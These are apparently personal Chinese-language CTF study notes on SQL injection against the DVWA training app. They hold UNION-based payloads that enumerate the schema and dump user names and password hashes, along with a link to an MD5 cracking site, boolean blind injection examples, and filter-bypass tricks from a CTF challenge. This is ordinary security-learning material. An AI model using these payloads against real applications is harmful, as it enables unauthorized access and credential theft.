---
title: "有关mysql的东西"
tags:
  - ctf
---

# DVWA 题解

## **SQL injection**

### low

```sql
1'
```

![image-20260904150534249](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904150534249.png)

```sql
1'order by 2-- -
```

![image-20260904150634120](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904150634120.png)

```sql
-1'union select 1,database()-- -
```

![image-20260904150726479](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904150726479.png)

```sql
-1'union select version(),(select group_concat(table_name) from information_schema.tables where table_schema='dvwa')--+-
```

![image-20260904151150768](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904151150768.png)

```sql
-1'union select version(),(select group_concat(column_name) from information_schema.columns where table_schema='dvwa' and table_name='users')--+-
```

![image-20260904151252937](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904151252937.png)

```sql
-1'union select 1,group_concat(user) from users--+-
```

![image-20260904151512620](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904151512620.png)

```sql
-1'union select 1,group_concat(password) from users--+-
```

![image-20260904151611057](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904151611057.png)

[md5在线解密破解,md5解密加密](https://www.cmd5.com/)

![image-20260904151702373](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904151702373.png)

结合起来：

```text
-1'union select user,password from users--+-
```

![image-20260904152045168](C:\Users\Administrator\AppData\Roaming\Typora\typora-user-images\image-20260904152045168.png)


## 布尔盲注

```sql
admin' and length(database())>10-- -
```

猜数据库的长度

- `substr(string,start,length)`截取字符串,而mysql中的start从1开始

```mysql
admin'and substr(database(),2,1)='a'-- -
```


```sql
SELECT * FROM table LIMIT offset, count
```


- `offset`：从第几行开始（**从0开始计数**）
- `count`：返回多少行

所以 `limit 0,1` 的意思是：

- **从第0行开始（即第一行），返回1条记录**


```sql
select 列名 from 表名 where 条件;
```

| `group_concat(table_name)`       | 把表名拼成一行        |
| -------------------------------- | --------------------- |
| `from information_schema.tables` | 数据源：系统表 tables |
| `where table_schema=database()`  | 过滤：只要当前库的表  |

闭合括号型sql注入

### 举例：**ezsql_3** from QingCen

username=admin&password=1') or 1=1 --

?username=admin')order by 4-- -

&password=1

?username=admin%27%29%20order%20by%205%23&password=x

?username=admin%27%29%20union select 1,2,3,4 %23&password=x


**闭合方式**

- 单引号
- 单引号括号
- 双引号
- 双引号括号


**一些报错**

```text
SQL Error: Unknown column 'flag' in 'where clause'
```


还有一种单引号闭合，但是引号在最后面


如果空格被过滤，那就用/**/


重叠绕过


如果1=’1‘不行就用 ||1
